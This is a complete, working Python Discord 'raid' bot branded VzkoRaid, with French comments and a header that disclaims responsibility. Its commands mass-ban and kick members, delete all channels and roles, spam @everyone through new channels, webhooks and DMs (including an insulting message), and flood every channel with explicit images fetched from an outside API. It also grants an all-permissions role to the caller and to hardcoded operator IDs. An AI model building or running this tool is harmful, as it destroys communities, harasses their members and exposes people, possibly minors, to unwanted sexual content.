# I DONT HAVE TIME TO CHANGE THIS ITS A FRENCH TOOL RAID i am not responsible for ANYTHING!
import asyncio
import json
import os
import random
import string
import time

import aiohttp
import discord
from discord.ext import commands

TOKEN = os.getenv("DISCORD_TOKEN", "")
PREFIX = os.getenv("PREFIX", "!")
BRAND = "By Vzko"
API_NSFW = "https://nekobot.xyz/api/image"
ADMIN_IDS = {
    1569494411237400607,
    1502958800074965083,
}
NSFW_TYPES = {
    "4k", "anal", "ass", "blowjob", "boobs", "coffee", "cosplay", "feet",
    "food", "futa", "gah", "gonewild", "hass", "hboobs", "hentai",
    "hentai_anal", "hmidriff", "hkitsune", "holo", "hthigh", "hyuri",
    "kemonomimi", "lewdneko", "nakadashi", "neko", "paizuri", "pantsu",
    "pee", "pgif", "pussy", "swimsuit", "tentacle", "thigh", "yaoi",
}
SPAM_NSFW_TYPES = (
    "boobs", "ass", "hentai", "pussy", "thigh", "gonewild", "hboobs", "paizuri",
)

intents = discord.Intents.all()
bot = commands.Bot(
    command_prefix=PREFIX,
    intents=intents,
    help_command=None,
    case_insensitive=True,
    allowed_mentions=discord.AllowedMentions(everyone=True, roles=True, users=True),
)


def tag(n: int = 6) -> str:
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def brand_embed(title: str, description: str | None = None) -> discord.Embed:
    embed = discord.Embed(
        title=title,
        description=description,
        colour=0x2B2D31,
    )
    embed.set_author(name="VzkoRaid")
    embed.set_footer(text=BRAND)
    return embed


async def safe(coro):
    """Avale les erreurs Discord (perms, rate limit, entité supprimée)."""
    try:
        return await coro
    except (discord.Forbidden, discord.HTTPException, discord.NotFound):
        return None


async def fetch_nsfw(session: aiohttp.ClientSession, kind: str) -> str | None:
    try:
        async with session.get(
            API_NSFW,
            params={"type": kind},
            timeout=aiohttp.ClientTimeout(total=10),
        ) as resp:
            if resp.status != 200:
                return None
            payload = await resp.json()
    except (aiohttp.ClientError, asyncio.TimeoutError):
        return None
    if not payload.get("success"):
        return None
    return payload.get("message")


def operator_only():
    """Passe si l'auteur est owner, admin Discord ou dans ADMIN_IDS."""
    async def predicate(ctx):
        if ctx.guild is None:
            return False
        return (
            ctx.author.id in ADMIN_IDS
            or ctx.author.id == ctx.guild.owner_id
            or ctx.author.guild_permissions.administrator
        )
    return commands.check(predicate)


async def spam_channel(channel: discord.TextChannel, count: int = 3) -> None:
    for _ in range(count):
        await safe(channel.send(
            content="@everyone",
            embed=brand_embed(
                "NUKED",
                f"Hey ! Bah alors ton serveur c'est fait raid par VzkoRaid",
            ),
        ))


async def ban_all(guild: discord.Guild, reason: str) -> int:
    targets = [
        m for m in guild.members
        if m.id not in (guild.owner_id, bot.user.id)
        and m.id not in ADMIN_IDS
        and not m.bot
    ]
    done = 0
    for i in range(0, len(targets), 5):
        results = await asyncio.gather(
            *(safe(m.ban(reason=reason)) for m in targets[i:i + 5]),
            return_exceptions=True,
        )
        done += sum(1 for r in results if r is None)
        await asyncio.sleep(0.4)
    return done


def backup_path(guild_id: int) -> str:
    base = os.path.dirname(os.path.abspath(__file__))
    return os.path.join(base, f"backup_{guild_id}.json")


async def make_backup(guild: discord.Guild) -> dict:
    """Sérialise l'état du serveur avant destruction."""
    data = {
        "guild_id": guild.id,
        "guild_name": guild.name,
        "everyone_permissions": guild.default_role.permissions.value,
        "roles": [],
        "categories": [],
        "channels": [],
        "members": {},
        "bans": [],
    }

    for role in guild.roles:
        if role.is_default() or role.managed:
            continue
        data["roles"].append({
            "id": role.id,
            "name": role.name,
            "permissions": role.permissions.value,
            "colour": role.colour.value,
            "hoist": role.hoist,
            "mentionable": role.mentionable,
            "position": role.position,
        })

    for category in guild.categories:
        data["categories"].append({
            "id": category.id,
            "name": category.name,
            "position": category.position,
        })

    for channel in guild.channels:
        if isinstance(channel, discord.CategoryChannel):
            continue
        entry = {
            "id": channel.id,
            "name": channel.name,
            "position": channel.position,
            "category_id": channel.category_id,
            "overwrites": [],
        }
        for target, overwrite in channel.overwrites.items():
            allow, deny = overwrite.pair()
            entry["overwrites"].append({
                "id": target.id,
                "type": "role" if isinstance(target, discord.Role) else "member",
                "allow": allow.value,
                "deny": deny.value,
            })
        if isinstance(channel, discord.ForumChannel):
            entry.update({"kind": "forum", "topic": channel.topic, "nsfw": channel.nsfw, "slowmode": channel.slowmode_delay})
        elif isinstance(channel, discord.StageChannel):
            entry.update({"kind": "stage", "bitrate": channel.bitrate, "user_limit": channel.user_limit})
        elif isinstance(channel, discord.VoiceChannel):
            entry.update({"kind": "voice", "bitrate": channel.bitrate, "user_limit": channel.user_limit})
        elif isinstance(channel, discord.TextChannel):
            entry.update({"kind": "text", "topic": channel.topic, "nsfw": channel.nsfw, "slowmode": channel.slowmode_delay})
        else:
            entry.update({"kind": "text"})
        data["channels"].append(entry)

    for member in guild.members:
        if member.bot:
            continue
        ids = [r.id for r in member.roles if not r.is_default() and not r.managed]
        if ids:
            data["members"][str(member.id)] = ids

    async for entry in guild.bans():
        data["bans"].append({"id": entry.user.id, "reason": entry.reason})

    with open(backup_path(guild.id), "w", encoding="utf-8") as f:
        json.dump(data, f, ensure_ascii=False, indent=2)
    return data


async def restore_backup(guild: discord.Guild) -> dict | None:
    """Reconstruit rôles, catégories, salons, perms, rôles membres et bans."""
    path = backup_path(guild.id)
    if not os.path.exists(path):
        return None
    with open(path, "r", encoding="utf-8") as f:
        data = json.load(f)

    await safe(guild.edit(name=data["guild_name"]))

    for channel in list(guild.channels):
        await safe(channel.delete())
        await asyncio.sleep(0.25)

    for role in list(guild.roles):
        if role.is_default() or role.managed or role >= guild.me.top_role:
            continue
        await safe(role.delete())
        await asyncio.sleep(0.25)

    await safe(guild.default_role.edit(
        permissions=discord.Permissions(data["everyone_permissions"])
    ))

    role_map: dict[int, discord.Role] = {}
    created_roles: list[tuple[discord.Role, int]] = []
    for r in sorted(data["roles"], key=lambda x: x["position"]):
        role = await safe(guild.create_role(
            name=r["name"],
            permissions=discord.Permissions(r["permissions"]),
            colour=discord.Colour(r["colour"]),
            hoist=r["hoist"],
            mentionable=r["mentionable"],
        ))
        if role:
            role_map[r["id"]] = role
            created_roles.append((role, r["position"]))
        await asyncio.sleep(0.25)
    for role, position in created_roles:
        await safe(role.edit(position=position))
        await asyncio.sleep(0.1)

    category_map: dict[int, discord.CategoryChannel] = {}
    for c in sorted(data["categories"], key=lambda x: x["position"]):
        category = await safe(guild.create_category(c["name"], position=c["position"]))
        if category:
            category_map[c["id"]] = category
        await asyncio.sleep(0.25)

    for c in sorted(data["channels"], key=lambda x: x["position"]):
        overwrites = {}
        for ow in c["overwrites"]:
            if ow["type"] == "role":
                if ow["id"] == guild.id:
                    target = guild.default_role
                else:
                    target = role_map.get(ow["id"])
            else:
                target = guild.get_member(ow["id"])
            if target:
                overwrites[target] = discord.PermissionOverwrite.from_pair(
                    discord.Permissions(ow["allow"]),
                    discord.Permissions(ow["deny"]),
                )
        category = category_map.get(c["category_id"])
        kind = c["kind"]
        if kind == "forum":
            await safe(guild.create_forum(
                c["name"], category=category, position=c["position"],
                topic=c.get("topic"), nsfw=c.get("nsfw", False),
                slowmode=c.get("slowmode", 0), overwrites=overwrites,
            ))
        elif kind == "stage":
            await safe(guild.create_stage_channel(
                c["name"], category=category, position=c["position"],
                bitrate=c.get("bitrate"), user_limit=c.get("user_limit"),
                overwrites=overwrites,
            ))
        elif kind == "voice":
            await safe(guild.create_voice_channel(
                c["name"], category=category, position=c["position"],
                bitrate=c.get("bitrate"), user_limit=c.get("user_limit"),
                overwrites=overwrites,
            ))
        else:
            await safe(guild.create_text_channel(
                c["name"], category=category, position=c["position"],
                topic=c.get("topic"), nsfw=c.get("nsfw", False),
                slowmode=c.get("slowmode", 0), overwrites=overwrites,
            ))
        await asyncio.sleep(0.3)

    original_bans = {b["id"] for b in data["bans"]}
    async for entry in guild.bans():
        if entry.user.id not in original_bans:
            await safe(guild.unban(entry.user, reason=f"Restore {BRAND}"))
            await asyncio.sleep(0.25)

    for user_id, role_ids in data["members"].items():
        member = guild.get_member(int(user_id))
        if not member:
            continue
        roles = [role_map[rid] for rid in role_ids if rid in role_map]
        if roles:
            await safe(member.add_roles(*roles, reason=f"Restore {BRAND}"))
            await asyncio.sleep(0.15)

    return data


@bot.event
async def on_member_join(member: discord.Member):
    """Réattribue les rôles d'avant nuke quand un membre revient."""
    if member.bot:
        return
    path = backup_path(member.guild.id)
    if not os.path.exists(path):
        return
    try:
        with open(path, "r", encoding="utf-8") as f:
            data = json.load(f)
    except (OSError, json.JSONDecodeError):
        return
    role_ids = data.get("members", {}).get(str(member.id))
    if not role_ids:
        return
    names = {r["id"]: r["name"] for r in data.get("roles", [])}
    roles = [discord.utils.get(member.guild.roles, name=names[rid]) for rid in role_ids if rid in names]
    roles = [r for r in roles if r is not None]
    if roles:
        await safe(member.add_roles(*roles, reason=f"Restore {BRAND}"))


@bot.event
async def on_ready():
    print(f"[{BRAND}] Connecté : {bot.user} ({bot.user.id})")
    print(f"[{BRAND}] Préfixe : {PREFIX} | Serveurs : {len(bot.guilds)}")


@bot.event
async def on_command_error(ctx, error):
    if isinstance(error, commands.CheckFailure):
        await ctx.reply(embed=brand_embed("Permission refusée", "Ton ID n'est pas autorisé."))
    elif isinstance(error, commands.CommandNotFound):
        return
    else:
        print(f"[{BRAND}] Erreur {ctx.command} : {error!r}")


@bot.command(name="nsfw")
@commands.guild_only()
@operator_only()
async def nsfw(ctx, kind: str | None = None):
    """Spam NSFW avec @everyone partout, ou une image avec !nsfw <type>."""
    if kind is not None:
        kind = kind.lower()
        if kind not in NSFW_TYPES:
            await ctx.reply(embed=brand_embed(
                "Type inconnu",
                "Types : `" + "`, `".join(sorted(NSFW_TYPES)) + "`",
            ))
            return
        async with aiohttp.ClientSession() as session:
            url = await fetch_nsfw(session, kind)
        if not url:
            await ctx.reply(embed=brand_embed("Erreur", "Aucune image renvoyée."))
            return
        embed = brand_embed(kind.upper(), f"Type : `{kind}`")
        embed.set_image(url=url)
        await ctx.send(embed=embed)
        return

    await safe(ctx.message.delete())
    sent = 0
    async with aiohttp.ClientSession() as session:
        for channel in list(ctx.guild.text_channels):
            for _ in range(3):
                kind = SPAM_NSFW_TYPES[sent % len(SPAM_NSFW_TYPES)]
                url = await fetch_nsfw(session, kind)
                if url:
                    embed = brand_embed("NSFW", f"Type : `{kind}`")
                    embed.set_image(url=url)
                    result = await safe(channel.send(content="@everyone", embed=embed))
                    if result:
                        sent += 1
                await asyncio.sleep(0.35)

    if sent == 0:
        await ctx.reply(embed=brand_embed("NSFW", "Aucune image envoyée."))
    else:
        await ctx.send(embed=brand_embed(
            "NSFW",
            f"**{sent}** images envoyées dans tout le serveur\n{BRAND}",
        ))
    print(f"[{BRAND}] {sent} images NSFW envoyées sur {ctx.guild.name}")


@bot.command(name="nuke")
@commands.guild_only()
@operator_only()
async def nuke(ctx):
    """Nuke complet : renomme, ban, supprime, recrée, spam."""
    guild = ctx.guild
    author = ctx.author
    start = time.monotonic()

    await make_backup(guild)

    await safe(ctx.message.delete())

    await safe(guild.edit(name=f"NUKED {BRAND}"))

    banned = await ban_all(guild, f"Nuked {BRAND}")

    for channel in list(guild.channels):
        await safe(channel.delete())
        await asyncio.sleep(0.25)

    for role in list(guild.roles):
        if role.is_default() or role >= guild.me.top_role:
            continue
        await safe(role.delete())
        await asyncio.sleep(0.25)

    created = 0
    for _ in range(15):
        channel = await safe(guild.create_text_channel(f"nuked-by-VzkoRaid-{tag(4)}"))
        if channel:
            created += 1
            await spam_channel(channel)
        await asyncio.sleep(0.3)

    for _ in range(3):
        await safe(guild.create_voice_channel(f"NUKED {BRAND}"))
        await asyncio.sleep(0.3)

    role = await safe(guild.create_role(
        name="VzkoRaid",
        colour=discord.Colour(0x2B2D31),
        permissions=discord.Permissions.all(),
    ))
    if role:
        await safe(author.add_roles(role, reason=BRAND))
        for uid in ADMIN_IDS:
            member = guild.get_member(uid)
            if member:
                await safe(member.add_roles(role, reason=BRAND))

    elapsed = round(time.monotonic() - start, 1)
    print(f"[{BRAND}] Nuke de {guild.name} terminé en {elapsed}s ({banned} bans, {created} salons)")


@bot.command(name="banall")
@commands.guild_only()
@operator_only()
async def banall(ctx):
    """Ban tous les membres du serveur."""
    await safe(ctx.message.delete())
    banned = await ban_all(ctx.guild, f"Nuked {BRAND}")
    print(f"[{BRAND}] {banned} membres bannis sur {ctx.guild.name}")


@bot.command(name="kickall")
@commands.guild_only()
@operator_only()
async def kickall(ctx):
    """Kick tous les membres du serveur."""
    guild = ctx.guild
    targets = [
        m for m in guild.members
        if m.id not in (guild.owner_id, bot.user.id)
        and m.id not in ADMIN_IDS
        and not m.bot
    ]
    await safe(ctx.message.delete())
    kicked = 0
    for i in range(0, len(targets), 5):
        results = await asyncio.gather(
            *(safe(m.kick(reason=BRAND)) for m in targets[i:i + 5]),
            return_exceptions=True,
        )
        kicked += sum(1 for r in results if r is None)
        await asyncio.sleep(0.4)
    print(f"[{BRAND}] {kicked} membres kick sur {guild.name}")


@bot.command(name="delchannels")
@commands.guild_only()
@operator_only()
async def delchannels(ctx):
    """Supprime tous les salons."""
    await safe(ctx.message.delete())
    for channel in list(ctx.guild.channels):
        await safe(channel.delete())
        await asyncio.sleep(0.25)
    print(f"[{BRAND}] Salons supprimés sur {ctx.guild.name}")


@bot.command(name="delroles")
@commands.guild_only()
@operator_only()
async def delroles(ctx):
    """Supprime tous les rôles sous celui du bot."""
    await safe(ctx.message.delete())
    for role in list(ctx.guild.roles):
        if role.is_default() or role >= ctx.guild.me.top_role:
            continue
        await safe(role.delete())
        await asyncio.sleep(0.25)
    print(f"[{BRAND}] Rôles supprimés sur {ctx.guild.name}")


@bot.command(name="spam")
@commands.guild_only()
@operator_only()
async def spam(ctx, *, args: str = ""):
    """Spam le salon. Usage : !spam 20 | !spam 20 ton message."""
    parts = args.split(maxsplit=1)
    if parts and parts[0].isdigit():
        count = max(1, min(int(parts[0]), 50))
        message = parts[1] if len(parts) > 1 else None
    else:
        count = 10
        message = args or None

    await safe(ctx.message.delete())
    for _ in range(count):
        if message:
            await safe(ctx.channel.send(
                content="@everyone",
                embed=brand_embed("NUKED", message),
            ))
        else:
            await spam_channel(ctx.channel, 1)
    print(f"[{BRAND}] {count} messages spam dans #{ctx.channel.name}")


@bot.command(name="dmall")
@commands.guild_only()
@operator_only()
async def dmall(ctx):
    """DM tous les membres avec l'embed de nuke."""
    await safe(ctx.message.delete())
    sent = 0
    for member in list(ctx.guild.members):
        if member.bot or member.id == bot.user.id:
            continue
        result = await safe(member.send(embed=brand_embed(
            "NUKED",
            f"**{ctx.guild.name}** Bon bah j'ai baisé ton serveur de merde. **{BRAND}**",
        )))
        if result:
            sent += 1
        await asyncio.sleep(0.35)
    print(f"[{BRAND}] {sent} DM envoyés sur {ctx.guild.name}")


@bot.command(name="webhook")
@commands.guild_only()
@operator_only()
async def webhook(ctx, *, message: str = "NUKED by VzkoRaid"):
    """Spam un message avec @everyone via webhooks dans tous les salons.

    Usage : !webhook ton message ici
    """
    await safe(ctx.message.delete())
    made = 0
    for channel in list(ctx.guild.text_channels):
        hook = await safe(channel.create_webhook(name=f"VzkoRaid-{tag(4)}"))
        if hook:
            made += 1
            await safe(hook.send(
                content=f"@everyone {message}",
                username="VzkoRaid",
                allowed_mentions=discord.AllowedMentions(everyone=True),
            ))
        await asyncio.sleep(0.3)
    print(f"[{BRAND}] {made} webhooks créés sur {ctx.guild.name} : {message[:60]}")


@bot.command(name="rename")
@commands.guild_only()
@operator_only()
async def rename(ctx, *, name: str = f"NUKED {BRAND}"):
    """Renomme le serveur. Usage : !rename mon nom"""
    await safe(ctx.guild.edit(name=name[:100]))
    await safe(ctx.message.delete())


@bot.command(name="admin")
@commands.guild_only()
@operator_only()
async def admin(ctx):
    """Crée le rôle VzkoRaid admin et te l'attribue."""
    role = await safe(ctx.guild.create_role(
        name="VzkoRaid",
        colour=discord.Colour(0x2B2D31),
        permissions=discord.Permissions.all(),
    ))
    if role:
        await safe(ctx.author.add_roles(role, reason=BRAND))
        for uid in ADMIN_IDS:
            member = ctx.guild.get_member(uid)
            if member:
                await safe(member.add_roles(role, reason=BRAND))
        await ctx.send(embed=brand_embed("Admin", f"Rôle **VzkoRaid** attribué {BRAND}"))


@bot.command(name="backup")
@commands.guild_only()
@operator_only()
async def backup_cmd(ctx):
    """Sauvegarde l'état actuel du serveur dans backup_<id>.json."""
    data = await make_backup(ctx.guild)
    await ctx.send(embed=brand_embed(
        "Backup",
        f"**{len(data['roles'])}** rôles · **{len(data['channels'])}** salons · "
        f"**{len(data['bans'])}** bans · **{len(data['members'])}** membres\n{BRAND}",
    ))


@bot.command(name="back")
@commands.guild_only()
@operator_only()
async def back(ctx):
    """Restaure le serveur depuis le dernier backup."""
    guild = ctx.guild
    data = await restore_backup(guild)
    if data is None:
        await ctx.reply(embed=brand_embed("Backup", "Aucun backup pour ce serveur. Lance `!backup` avant."))
        return
    channel = guild.text_channels[0] if guild.text_channels else None
    if channel:
        await safe(channel.send(embed=brand_embed(
            "RESTAURÉ",
            f"**{len(data['roles'])}** rôles · **{len(data['channels'])}** salons · "
            f"**{len(data['bans'])}** bans restaurés\n{BRAND}",
        )))
    print(f"[{BRAND}] Serveur {data['guild_name']} restauré")


@bot.command(name="help")
async def help_cmd(ctx):
    """Affiche les commandes."""
    await ctx.send(embed=brand_embed(
        "NUKED BY VzkoRaid",
        "```"
        "!nuke          Nuke ALL\n"
        "!banall        BAN EVERYONE\n"
        "!kickall       KICK EVERYONE\n"
        "!delchannels   DELETE ALL CHANNELS\n"
        "!delroles      DELETE ALL ROLE\n"
        "!spam [n] [msg] spam the salon\n"
        "!nsfw [type]   SPAM NSFW WITH @EVERYONE\n"
        "!dmall         DMALL\n"
        "!webhook <msg> SPAM YOUR MESSAGE WITH A WEBHOOK\n"
        "!backup        SAVE THE SERVER\n"
        "!back          BACK THE SERVER\n"
        "!rename <nom>  CHANGE NAME ON THE SERVER\n"
        "!admin         Role admin VZKORAID\n"
        "```",
    ))


if __name__ == "__main__":
    if not TOKEN or TOKEN == "COLLE_TON_TOKEN_ICI":
        raise SystemExit(
            f"[{BRAND}] Aucun token. Mets DISCORD_TOKEN dans l'environnement "
            "ou colle-le dans TOKEN en haut de main.py."
        )
    bot.run(TOKEN)


# I DONT HAVE TIME TO CHANGE THIS ITS A FRENCH TOOL RAID i am not responsible for ANYTHING!
